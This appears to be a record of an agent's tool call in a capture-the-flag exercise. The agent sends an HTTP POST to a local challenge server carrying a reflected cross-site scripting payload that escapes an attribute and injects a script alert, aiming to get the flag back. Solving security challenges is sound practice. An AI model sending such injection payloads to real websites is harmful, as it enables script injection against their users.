# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"提交已证实的逃逸 payload，让攻略台通过 PhantomJS 检测并回显 flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"solution":"\"\u003e\u003cscript\u003ealert(\"XSS\")\u003c/script\u003e"},"keyword":"flag","max-body-size":4096,"method":"POST","save-packet":true,"timeout":20,"url":"http://127.0.0.1:32972/page"},"identifier":"trigger_xss_get_flag"}
```

